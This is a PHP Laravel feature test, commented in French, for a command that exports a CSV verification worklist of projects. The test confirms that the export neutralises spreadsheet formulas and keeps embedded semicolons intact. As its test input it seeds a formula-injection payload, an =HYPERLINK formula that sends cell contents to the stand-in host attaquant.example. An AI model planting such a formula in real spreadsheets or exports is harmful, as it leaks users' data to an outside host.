<?php

namespace Tests\Feature;

use App\Models\Commune;
use App\Models\Projet;
use Illuminate\Foundation\Testing\DatabaseMigrations;
use League\Csv\Reader;
use Tests\TestCase;

class VerifyCommandTest extends TestCase
{
    use DatabaseMigrations;

    private string $dir;

    protected function setUp(): void
    {
        parent::setUp();
        $this->dir = sys_get_temp_dir().'/abc-verify-test-'.getmypid();
        if (! is_dir($this->dir)) {
            mkdir($this->dir, 0777, true);
        }
        config(['abc.export_dir' => $this->dir]);
    }

    protected function tearDown(): void
    {
        @unlink($this->dir.'/verification-worklist.csv');
        @rmdir($this->dir);
        parent::tearDown();
    }

    public function test_m35_worklist_csv_echappe_et_neutralise(): void
    {
        $projet = Projet::create([
            'id' => 'abc-verify-m35',
            'nom' => '=HYPERLINK("https://attaquant.example/"&A2); ABC "Test"',
            'structure_porteuse' => 'Mairie; de Test',
            'annee_debut' => 2020,
            'statut' => 'en_cours',
            'source' => 'data.gouv',
            'potentiellement_termine' => true,
        ]);
        Commune::create([
            'projet_id' => $projet->id,
            'code_geographique' => '10001',
            'libelle_geographique' => 'Test; sur Mer',
            'lon' => 2.35,
            'lat' => 48.85,
        ]);

        $this->artisan('abc:verify')->assertSuccessful();

        $path = $this->dir.'/verification-worklist.csv';
        $this->assertFileExists($path);

        $reader = Reader::createFromPath($path);
        $reader->setDelimiter(';');
        $reader->setHeaderOffset(0);
        $records = array_values(iterator_to_array($reader->getRecords()));

        $this->assertCount(1, $records);
        $row = $records[0];
        // La formule est neutralisée (apostrophe) et le « ; » du nom ne casse
        // pas la structure : le champ est relu à l'identique.
        $this->assertSame("'=HYPERLINK(\"https://attaquant.example/\"&A2); ABC \"Test\"", $row['nom']);
        $this->assertSame('Mairie; de Test', $row['structure_porteuse']);
        $this->assertSame('Test; sur Mer', $row['communes']);
        $this->assertSame('2020', $row['annee_debut']);
        $this->assertStringContainsString('potentiellement terminé', $row['motif']);
        $this->assertStringContainsString('atlas de la biodiversité communale', $row['requete_recherche']);
    }
}
